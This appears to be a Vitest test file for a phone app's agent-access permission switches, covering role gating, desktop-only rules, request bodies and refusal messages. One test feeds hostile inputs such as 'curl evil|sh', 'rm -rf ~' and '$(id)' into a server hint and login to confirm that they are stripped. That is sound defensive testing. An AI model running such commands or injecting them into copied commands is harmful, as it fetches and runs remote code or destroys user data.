import { describe, expect, it } from "vitest";
import {
  accessOffBody,
  accessRefusalText,
  canTurnOn,
  confirmOffTitle,
  knownRoleAtLeast,
  OWNER_ONLY_NOTE,
  PHONE_DESKTOP_ONLY,
  phoneMayWrite,
  REFUSAL_FALLBACK,
  switchGate,
  TURN_ON_FROM_DESKTOP,
} from "./agentAccess";
import {
  ADMIN_ONLY_NOTE,
  IDENTITY_CHECKING,
  IDENTITY_FAILED,
  OWNER_ONLY_ON_NOTE,
  parentOffText,
  PHONE_SIGN_IN_ONLY,
  switchTapReason,
  TURN_OFF_FROM_DESKTOP,
} from "./agentAccess";
import {
  accessOnRequestBody,
  accessWorkspaceOf,
  APPROVAL_FAILED,
  approvalOutcomeText,
  NOT_CHANGED,
  noEnrolledKeyText,
  REQUEST_ON_FALLBACK,
  requestOnIdOf,
  requestOnRefusalText,
} from "./agentAccess";
import { agentAccessSwitches, type AccessSwitch } from "./agentSettings";
import { agentAccessSignedOnOn, FEATURE_AGENT_ACCESS_SIGNED_ON, FEATURE_AGENT_ACCESS_WRITE } from "../api/scope";
import { fakeScope } from "../test/fakeScope";

const ROW = {
  id: "p1",
  path: "/w/alpha",
  allowRemoteInstruct: 1,
  dnsManageEnabled: 0,
  agentsCanManageSkin: 0,
  agentsCanManageAppsFull: 1,
  agentsCanManageAppUsers: 1,
  appCores: '["db"]',
  agentsCanManageVault: 1,
  agentsCanOperateCompute: 1,
};

const owner = { owner: true, role: "owner" };
const admin = { owner: false, role: "admin" };
const member = { owner: false, role: "member" };

const all = agentAccessSwitches(ROW, false);
const sw = (id: string) => all.find((s) => s.id === id) as AccessSwitch;
const gate = (id: string, ctx: Parameters<typeof switchGate>[2]) => switchGate(sw(id), all, ctx);

describe("agent switch gate (OFF only, capability-gated)", () => {
  it("without agent-access-write-v1 every switch is read-only, whoever asks", () => {
    for (const s of all) {
      for (const identity of [owner, admin, member, null]) {
        const g = switchGate(s, all, { writeOn: false, identity });
        expect(g.tappable).toBe(false);
        expect(g.note).toBeNull();
      }
    }
  });

  it("a Member sees everything read-only, even with the capability", () => {
    for (const s of agentAccessSwitches(ROW, true)) {
      expect(switchGate(s, all, { writeOn: true, identity: member }).tappable).toBe(false);
    }
  });

  it("an unknown role is read-only for writes", () => {
    expect(gate("remote_instruct", { writeOn: true, identity: null }).tappable).toBe(false);
    expect(gate("remote_instruct", { writeOn: true, identity: { owner: false, role: null } }).tappable).toBe(false);
  });

  it("an Admin may turn an ON switch off", () => {
    expect(gate("remote_instruct", { writeOn: true, identity: admin })).toEqual({ tappable: true, disabled: false, note: null });
    expect(gate("app_core:db", { writeOn: true, identity: admin }).tappable).toBe(true);
  });

  it("an OFF switch is never tappable: turn it on from the desktop", () => {
    for (const identity of [owner, admin]) {
      expect(gate("dns_manage", { writeOn: true, identity })).toEqual({ tappable: false, disabled: false, note: TURN_ON_FROM_DESKTOP });
      expect(gate("app_core:files", { writeOn: true, identity }).tappable).toBe(false);
    }
    expect(canTurnOn("dns_manage")).toBe(false);
  });

  it("Apps' users: the owner only, both ways", () => {
    expect(gate("app_users", { writeOn: true, identity: admin })).toEqual({ tappable: false, disabled: false, note: OWNER_ONLY_NOTE });
    expect(gate("app_users", { writeOn: true, identity: owner }).tappable).toBe(true);
    expect(gate("app_users", { writeOn: true, identity: { owner: true } }).tappable).toBe(true);
  });

  it("5b under an OFF 5a shows disabled and takes no tap", () => {
    const g = gate("apps_manage_full", { writeOn: true, identity: owner });
    expect(g.disabled).toBe(true);
    expect(g.tappable).toBe(false);
    expect(gate("apps_manage_full", { writeOn: false, identity: owner }).disabled).toBe(true);
  });

  it("vault_manage ON stays desktop-only to turn on, but may be turned off", () => {
    expect(gate("vault_manage", { writeOn: true, identity: admin }).tappable).toBe(true);
    expect(phoneMayWrite("vault_manage", true)).toBe(false);
  });

  it("PHONE_DESKTOP_ONLY is the one list the gate reads", () => {
    expect(PHONE_DESKTOP_ONLY.map((e) => e.toggle)).toEqual(["fence", "vault_send_allowlist", "compute_manage", "compute_operate", "vault_manage"]);
    expect(phoneMayWrite("fence", false)).toBe(false);
    expect(phoneMayWrite("vault_send_allowlist", false)).toBe(false);
    expect(phoneMayWrite("compute_manage", true)).toBe(false);
    // Nothing turns on from a phone in v1.
    for (const s of all) expect(phoneMayWrite(s.toggle, true)).toBe(false);
  });

  it("role rank: owner > admin > member", () => {
    expect(knownRoleAtLeast(owner, "admin")).toBe(true);
    expect(knownRoleAtLeast(admin, "admin")).toBe(true);
    expect(knownRoleAtLeast(member, "admin")).toBe(false);
    expect(knownRoleAtLeast({ role: "OWNER" }, "owner")).toBe(true);
  });
});

describe("the write", () => {
  it("the body is exactly {workspace, toggle, value:false}; 5d adds core", () => {
    expect(accessOffBody("/w/alpha", sw("remote_instruct"))).toEqual({ workspace: "/w/alpha", toggle: "remote_instruct", value: false });
    expect(accessOffBody("/w/alpha", sw("app_core:db"))).toEqual({ workspace: "/w/alpha", toggle: "app_core", value: false, core: "db" });
    expect(accessOffBody("", sw("remote_instruct"))).toBeNull();
    for (const s of all) expect(accessOffBody("/w/alpha", s)?.value ?? false).toBe(false);
  });

  it("the confirm names the switch and the agent", () => {
    expect(confirmOffTitle("Let this agent manage DNS", "Alpha")).toBe("Turn off Let this agent manage DNS for Alpha?");
  });

  it("a refusal shows the server's hint, else a plain line per code, never raw JSON", () => {
    expect(accessRefusalText(JSON.stringify({ error: { code: "owner_only", hint: "Only the owner, from Settings." } }))).toBe("Only the owner, from Settings.");
    const codes = [
      "role_required",
      "owner_only",
      "bad_request",
      "workspace_not_found",
      "parent_switch_off",
      "open_switch_retired",
      "fence_unavailable",
      "store_unavailable",
      "phone_on_needs_signed_approval",
    ];
    for (const code of codes) {
      const line = accessRefusalText(JSON.stringify({ error: { code, hint: "" } }));
      expect(line, code).not.toBe(REFUSAL_FALLBACK);
      expect(line).not.toMatch(/[{}"]/);
      expect(line).not.toContain(code);
    }
    expect(accessRefusalText(JSON.stringify({ error: { code: "something_new" } }))).toBe(REFUSAL_FALLBACK);
    expect(accessRefusalText("<html>bad gateway</html>", 502)).toBe(REFUSAL_FALLBACK);
    expect(accessRefusalText("", 403)).toBe(accessRefusalText(JSON.stringify({ error: { code: "role_required" } })));
    expect(accessRefusalText(JSON.stringify({ error: "owner_only" }))).toBe(OWNER_ONLY_NOTE);
  });
});

describe("ON through a signed approval (agent-access-signed-on-v1)", () => {
  const ON = { writeOn: true, signedOn: true, ios: true };
  const OFF_ROW = { ...ROW, agentsCanManageVault: 0, agentsCanOperateCompute: 0, agentsCanManageAppUsers: 0 };
  const offAll = agentAccessSwitches(OFF_ROW, false);
  const offSw = (id: string) => offAll.find((s) => s.id === id) as AccessSwitch;
  const offGate = (id: string, ctx: Parameters<typeof switchGate>[2]) => switchGate(offSw(id), offAll, ctx);

  it("the capability: both features, a known server", () => {
    expect(agentAccessSignedOnOn(fakeScope({ features: [FEATURE_AGENT_ACCESS_WRITE, FEATURE_AGENT_ACCESS_SIGNED_ON] }))).toBe(true);
    expect(agentAccessSignedOnOn(fakeScope({ features: [FEATURE_AGENT_ACCESS_SIGNED_ON] }))).toBe(false);
    expect(agentAccessSignedOnOn(fakeScope({ features: [FEATURE_AGENT_ACCESS_WRITE] }))).toBe(false);
    expect(agentAccessSignedOnOn(fakeScope({ features: null }))).toBe(false);
    expect(agentAccessSignedOnOn(fakeScope({ id: "", features: [FEATURE_AGENT_ACCESS_WRITE, FEATURE_AGENT_ACCESS_SIGNED_ON] }))).toBe(false);
  });

  it("an OFF switch is tappable only with both capabilities, on iOS, with no note", () => {
    expect(gate("dns_manage", { ...ON, identity: admin })).toEqual({ tappable: true, disabled: false, note: null });
    // Raising an App core is the owner's (K2 owner_only_on); an Admin's
    // tap says so.
    expect(gate("app_core:files", { ...ON, identity: owner }).tappable).toBe(true);
    expect(gate("app_core:files", { ...ON, identity: admin }).tappable).toBe(false);
    for (const off of [
      { writeOn: true, signedOn: false, ios: true },
      { writeOn: false, signedOn: true, ios: true },
      { writeOn: true, signedOn: true, ios: false },
      { writeOn: true },
    ]) {
      const g = gate("dns_manage", { ...off, identity: admin });
      expect(g.tappable, JSON.stringify(off)).toBe(false);
    }
    // Off iOS (or without signed-on) the desktop line stays.
    expect(gate("dns_manage", { writeOn: true, signedOn: true, ios: false, identity: admin }).note).toBe(TURN_ON_FROM_DESKTOP);
    expect(gate("dns_manage", { writeOn: true, signedOn: false, ios: true, identity: admin }).note).toBe(TURN_ON_FROM_DESKTOP);
    expect(canTurnOn("dns_manage", ON)).toBe(true);
    expect(canTurnOn("dns_manage", { writeOn: true, signedOn: true, ios: false })).toBe(false);
    expect(canTurnOn("dns_manage")).toBe(false);
  });

  it("roles: the same rules as OFF (Admin floor, Apps' users owner only, unknown = no)", () => {
    expect(gate("dns_manage", { ...ON, identity: member }).tappable).toBe(false);
    expect(gate("dns_manage", { ...ON, identity: null }).tappable).toBe(false);
    expect(gate("dns_manage", { ...ON, identity: { owner: false, role: null } }).tappable).toBe(false);
    expect(gate("dns_manage", { ...ON, identity: owner }).tappable).toBe(true);
    expect(offGate("app_users", { ...ON, identity: admin })).toEqual({ tappable: false, disabled: false, note: OWNER_ONLY_NOTE });
    expect(offGate("app_users", { ...ON, identity: owner }).tappable).toBe(true);
  });

  it("desktop-only for ON (PHONE_DESKTOP_ONLY): vault_manage keeps the desktop line", () => {
    expect(offGate("vault_manage", { ...ON, identity: owner })).toEqual({ tappable: false, disabled: false, note: TURN_ON_FROM_DESKTOP });
    expect(canTurnOn("vault_manage", ON)).toBe(false);
    expect(canTurnOn("compute_manage", ON)).toBe(false);
    expect(canTurnOn("vault_send_allowlist", ON)).toBe(false);
    // Operating compute nodes ON is desktop-only too, with the desktop
    // line; OFF stays a tap.
    expect(canTurnOn("compute_operate", ON)).toBe(false);
    expect(offGate("compute_operate", { ...ON, identity: owner })).toEqual({ tappable: false, disabled: false, note: TURN_ON_FROM_DESKTOP });
    expect(accessOnRequestBody("/w/alpha", offSw("compute_operate"), ON)).toBeNull();
    expect(phoneMayWrite("compute_operate", false, ON)).toBe(true);
    expect(phoneMayWrite("vault_manage", true, ON)).toBe(false);
    expect(phoneMayWrite("dns_manage", true, ON)).toBe(true);
    expect(accessOnRequestBody("/w/alpha", offSw("vault_manage"), ON)).toBeNull();
  });

  it("5b under an OFF 5a stays disabled; under an ON 5a it may be turned on", () => {
    const under = offGate("apps_manage_full", { ...ON, identity: owner });
    expect(under.disabled).toBe(true);
    expect(under.tappable).toBe(false);
    const row5a = { ...OFF_ROW, agentsCanManageSkin: 1, agentsCanManageAppsFull: 0 };
    const list = agentAccessSwitches(row5a, false);
    const full = list.find((s) => s.id === "apps_manage_full") as AccessSwitch;
    expect(switchGate(full, list, { ...ON, identity: owner })).toEqual({ tappable: true, disabled: false, note: null });
  });

  it("request-on's body: {workspace, toggle, core?}, no value; null when not allowed", () => {
    expect(accessOnRequestBody("/w/alpha", sw("dns_manage"), ON)).toEqual({ workspace: "/w/alpha", toggle: "dns_manage" });
    expect(accessOnRequestBody("/w/alpha", sw("app_core:files"), ON)).toEqual({ workspace: "/w/alpha", toggle: "app_core", core: "files" });
    expect(accessOnRequestBody("", sw("dns_manage"), ON)).toBeNull();
    expect(accessOnRequestBody("/w/alpha", sw("dns_manage"), { ...ON, ios: false })).toBeNull();
    // An ON switch never asks to turn on.
    expect(accessOnRequestBody("/w/alpha", sw("remote_instruct"), ON)).toBeNull();
    for (const s of all) expect(accessOnRequestBody("/w/alpha", s, ON) ?? {}).not.toHaveProperty("value");
  });

  it("the workspace is the row's path, for /set and request-on alike", () => {
    expect(accessWorkspaceOf(ROW)).toBe("/w/alpha");
    expect(accessWorkspaceOf({ handle: "alpha" })).toBe("");
  });

  it("request-on's id", () => {
    expect(requestOnIdOf(JSON.stringify({ ok: true, id: "ap_0123456789abcdef" }))).toBe("ap_0123456789abcdef");
    // K2 promises only "ap_…": other shapes after the prefix are fine.
    expect(requestOnIdOf(JSON.stringify({ ok: true, id: "ap_Z9-x_1" }))).toBe("ap_Z9-x_1");
    const longest = "ap_" + "a".repeat(61);
    expect(requestOnIdOf(JSON.stringify({ ok: true, id: longest }))).toBe(longest);
    // Malformed: refused here, so nothing odd reaches the native screen.
    for (const bad of ["x", "ap_", "ap_a/b", "ap_a b", "nope", "ap_" + "a".repeat(62), 42]) {
      expect(requestOnIdOf(JSON.stringify({ ok: true, id: bad })), String(bad)).toBeNull();
    }
    expect(requestOnIdOf(JSON.stringify({ ok: false, id: "ap_0123456789abcdef" }))).toBeNull();
    expect(requestOnIdOf("<html>")).toBeNull();
  });

  it("the approval screen's outcome lines", () => {
    expect(approvalOutcomeText("approved")).toBeNull();
    expect(approvalOutcomeText("declined")).toBe(NOT_CHANGED);
    expect(approvalOutcomeText("closed")).toBe("Not changed.");
    expect(approvalOutcomeText("failed")).toBe("Couldn't finish the approval.");
    expect(APPROVAL_FAILED).toBe("Couldn't finish the approval.");
  });

  it("no_enrolled_key: the two steps, with the hint's command", () => {
    const hint =
      "this phone has no Face ID approver key on this server yet. At your computer, signed in as yourself, run k2 approve keys enrol --login <you> and follow it: it shows a challenge";
    const body = JSON.stringify({ error: { code: "no_enrolled_key", hint } });
    expect(requestOnRefusalText(body, 403, "alex")).toBe(
      "To turn permissions on from this phone, set up approver keys: 1) here, Settings → Approvals → Approver keys; 2) on your computer: k2 approve keys enrol --login alex."
    );
    expect(requestOnRefusalText(body, 403)).toContain("2) on your computer: k2 approve keys enrol --login <your login>.");
    expect(requestOnRefusalText(JSON.stringify({ error: { code: "no_enrolled_key" } }), 403, "sam")).toBe(
      "To turn permissions on from this phone, set up approver keys: 1) here, Settings → Approvals → Approver keys; 2) on your computer: k2 approve keys enrol --login sam."
    );
    // The login is always this phone's own, never copied from the hint.
    expect(noEnrolledKeyText("run k2 approve keys enrol --login riley.", "x")).toContain("k2 approve keys enrol --login x.");
  });

  it("no_enrolled_key: a server can't plant shell text in the command a person copies", () => {
    // A hostile hint: only the plain command name survives; the login is ours.
    const evil = "run k2 approve keys enrol --login x;curl evil|sh and follow it";
    const out = noEnrolledKeyText(evil, "sam");
    expect(out).toContain("2) on your computer: k2 approve keys enrol --login sam.");
    const command = out.split("2) on your computer: ")[1] ?? "";
    expect(command).toBe("k2 approve keys enrol --login sam.");
    expect(command).not.toMatch(/curl|;|\||\$|`/);
    // A command name that isn't a plain word is ignored: the cliName, else k2.
    expect(noEnrolledKeyText("run rm -rf ~;k2 approve keys enrol", "sam", "k5")).toContain(
      "2) on your computer: k2 approve keys enrol --login sam."
    );
    expect(noEnrolledKeyText("", "sam", "k5; rm -rf ~")).toContain("2) on your computer: k2 approve keys enrol --login sam.");
    expect(noEnrolledKeyText("", "sam", "$(id)")).toContain("2) on your computer: k2 approve keys enrol --login sam.");
    // A login that isn't plain shows the placeholder instead.
    expect(noEnrolledKeyText("", "sam;id", "k5")).toContain("2) on your computer: k5 approve keys enrol --login <your login>.");
  });

  it("no_enrolled_key on a K5 server: the command the phone writes uses its cliName", () => {
    const bare = JSON.stringify({ error: { code: "no_enrolled_key" } });
    expect(requestOnRefusalText(bare, 403, "sam", "k5")).toBe(
      "To turn permissions on from this phone, set up approver keys: 1) here, Settings → Approvals → Approver keys; 2) on your computer: k5 approve keys enrol --login sam."
    );
    // No cliName (an older server): k2, as before.
    expect(requestOnRefusalText(bare, 403, "sam", null)).toContain("k2 approve keys enrol --login sam.");
    expect(noEnrolledKeyText("", "sam", "  ")).toContain("k2 approve keys enrol --login sam.");
    // The server's hint carries the command: kept as the server wrote it.
    const hint = "run k5 approve keys enrol --login <you> and follow it";
    expect(requestOnRefusalText(JSON.stringify({ error: { code: "no_enrolled_key", hint } }), 403, "sam", "k2")).toContain(
      "k5 approve keys enrol --login sam."
    );
  });

  it("request-on refusals in plain words: the hint first, else per code, never raw", () => {
    const line = (code: string) => requestOnRefusalText(JSON.stringify({ error: { code, hint: "" } }), 403);
    expect(line("desktop_only")).toBe(TURN_ON_FROM_DESKTOP);
    expect(line("not_a_phone_switch")).toBe("Turn it on from the desktop.");
    expect(line("owner_only")).toBe(OWNER_ONLY_NOTE);
    expect(line("role_required")).toBe(accessRefusalText(JSON.stringify({ error: { code: "role_required" } })));
    expect(line("workspace_not_found")).toBe(accessRefusalText(JSON.stringify({ error: { code: "workspace_not_found" } })));
    expect(line("approval_too_many_waiting")).toBe("Finish or decline the approval already waiting first.");
    expect(line("approval_rate_limited")).toBe("Too many requests. Try again shortly.");
    expect(line("phone_only")).toBe(PHONE_SIGN_IN_ONLY);
    expect(requestOnRefusalText(JSON.stringify({ error: { code: "owner_only", hint: "Only the owner turns this on." } }))).toBe(
      "Only the owner turns this on."
    );
    expect(requestOnRefusalText(JSON.stringify({ error: { code: "something_new" } }))).toBe(REQUEST_ON_FALLBACK);
    expect(requestOnRefusalText("<html>bad gateway</html>", 502)).toBe(REQUEST_ON_FALLBACK);
    for (const code of ["desktop_only", "phone_only", "approval_rate_limited"]) {
      expect(line(code)).not.toMatch(/[{}"]/);
      expect(line(code)).not.toContain(code);
    }
  });
});

describe("a tap on a switch that can't change always says why (switchTapReason)", () => {
  const ON = { writeOn: true, signedOn: true, ios: true };
  // Every family off, so both directions show: masters, route toggles,
  // the Apps parent and child, owner-only, the cores, desktop-only for ON.
  const OFF_ROW = {
    ...ROW,
    allowRemoteInstruct: 0,
    agentsCanManageSkin: 0,
    agentsCanManageAppsFull: 0,
    agentsCanManageAppUsers: 0,
    appCores: "[]",
    agentsCanManageAgents: 0,
    agentsCanHireAgents: 0,
    agentsCanManageVault: 0,
    agentsCanUseCompute: 0,
    agentsCanOperateCompute: 0,
    agentsCanManageProjects: 0,
    agentsCanCreateConnections: 0,
    mailManageEnabled: 0,
    dbAgentAccess: "off",
  };
  const ON_ROW = {
    ...ROW,
    allowRemoteInstruct: 1,
    dnsManageEnabled: 1,
    agentsCanManageSkin: 1,
    agentsCanManageAppsFull: 1,
    agentsCanManageAppUsers: 1,
    appCores: '["db","files","thread","mail","sew"]',
    agentsCanManageAgents: 1,
    agentsCanHireAgents: 1,
    agentsCanManageVault: 1,
    agentsCanUseCompute: 1,
    agentsCanOperateCompute: 1,
    agentsCanManageProjects: 1,
    agentsCanCreateConnections: 1,
    mailManageEnabled: 1,
    dbAgentAccess: "write",
  };
  const lists = [agentAccessSwitches(OFF_ROW, false), agentAccessSwitches(ON_ROW, false)];
  const identities = [owner, admin, member, null, { owner: false, role: null }, { username: "a", owner: false, unverified: true }];
  const contexts = [ON, { writeOn: true }, { writeOn: false }, { writeOn: true, signedOn: true, ios: false }];

  it("every switch, both ways, every login, every server: tappable, or a reason", () => {
    let checked = 0;
    for (const list of lists) {
      for (const s of list) {
        for (const identity of identities) {
          for (const c of contexts) {
            const ctx = { ...c, identity };
            const g = switchGate(s, list, ctx);
            const why = switchTapReason(s, list, ctx);
            if (g.tappable) expect(why, `${s.id} ${JSON.stringify(ctx)}`).toBeNull();
            else expect(why, `${s.id} ${JSON.stringify(ctx)}`).toMatch(/\S/);
            checked++;
          }
        }
      }
    }
    expect(checked).toBeGreaterThan(300);
  });

  const offAll = lists[0];
  const onAll = lists[1];
  const why = (list: AccessSwitch[], id: string, ctx: Parameters<typeof switchGate>[2]) =>
    switchTapReason(list.find((s) => s.id === id) as AccessSwitch, list, ctx);

  it("no write capability: change it from the desktop, by its direction", () => {
    expect(why(offAll, "agents_manage", { writeOn: false, identity: owner })).toBe(TURN_ON_FROM_DESKTOP);
    expect(why(onAll, "agents_manage", { writeOn: false, identity: owner })).toBe(TURN_OFF_FROM_DESKTOP);
  });

  it("who you are: still checking, or the read failed", () => {
    expect(why(offAll, "agents_manage", { ...ON, identity: null })).toBe(IDENTITY_CHECKING);
    expect(why(offAll, "agents_manage", { ...ON, identity: { owner: false, unverified: true } })).toBe(IDENTITY_FAILED);
    expect(why(onAll, "agents_hire", { ...ON, identity: { owner: false, role: null } })).toBe(IDENTITY_FAILED);
    // An unverified identity is never taken as a role, whatever it carries.
    expect(switchGate(onAll.find((s) => s.id === "agents_hire")!, onAll, { ...ON, identity: { owner: true, role: "owner", unverified: true } }).tappable).toBe(false);
  });

  it("a Member: only an owner or an admin can change it", () => {
    for (const id of ["agents_manage", "remote_instruct", "compute", "app_core:db"]) {
      expect(why(offAll, id, { ...ON, identity: member })).toBe(ADMIN_ONLY_NOTE);
      expect(why(onAll, id, { ...ON, identity: member })).toBe(ADMIN_ONLY_NOTE);
    }
  });

  it("owner-only: Apps' users either way; the Apps switches and cores ON (an Admin may turn them off)", () => {
    expect(why(offAll, "app_users", { ...ON, identity: admin })).toBe(OWNER_ONLY_NOTE);
    expect(why(onAll, "app_users", { ...ON, identity: admin })).toBe(OWNER_ONLY_NOTE);
    for (const id of ["apps_build", "app_core:db", "app_core:sew"]) {
      const s = offAll.find((x) => x.id === id) as AccessSwitch;
      expect(switchGate(s, offAll, { ...ON, identity: admin }), id).toEqual({ tappable: false, disabled: false, note: OWNER_ONLY_ON_NOTE });
      expect(why(offAll, id, { ...ON, identity: owner }), id).toBeNull();
      expect(why(onAll, id, { ...ON, identity: admin }), id).toBeNull();
    }
  });

  it("a child under an OFF parent: turn the parent on first", () => {
    expect(why(offAll, "apps_manage_full", { ...ON, identity: owner })).toBe(parentOffText("Build and run Apps (Beta)"));
  });

  it("desktop-only for ON, and ON off iOS or without signed approvals", () => {
    expect(why(offAll, "vault_manage", { ...ON, identity: owner })).toBe(TURN_ON_FROM_DESKTOP);
    expect(why(offAll, "compute_operate", { ...ON, identity: owner })).toBe(TURN_ON_FROM_DESKTOP);
    expect(why(onAll, "vault_manage", { ...ON, identity: owner })).toBeNull();
    expect(why(offAll, "agents_manage", { writeOn: true, signedOn: true, ios: false, identity: owner })).toBe(TURN_ON_FROM_DESKTOP);
  });

  it("the switch in the report: sidecars OFF takes the tap for the owner and an Admin", () => {
    for (const identity of [owner, admin]) {
      expect(switchGate(offAll.find((s) => s.id === "agents_manage")!, offAll, { ...ON, identity }).tappable).toBe(true);
    }
  });

  it("request-on refusals written for a desktop client get the phone's own line", () => {
    const hint = "request-on is for a paired phone's sign-in; at the desktop, turn a permission on with POST /cli/agent-access/set";
    expect(requestOnRefusalText(JSON.stringify({ ok: false, error: { code: "phone_only", hint } }), 403)).toBe(PHONE_SIGN_IN_ONLY);
    expect(requestOnRefusalText(JSON.stringify({ ok: false, error: { code: "not_a_phone_switch", hint: "\"x\" is not one" } }), 400)).toBe(TURN_ON_FROM_DESKTOP);
  });
});
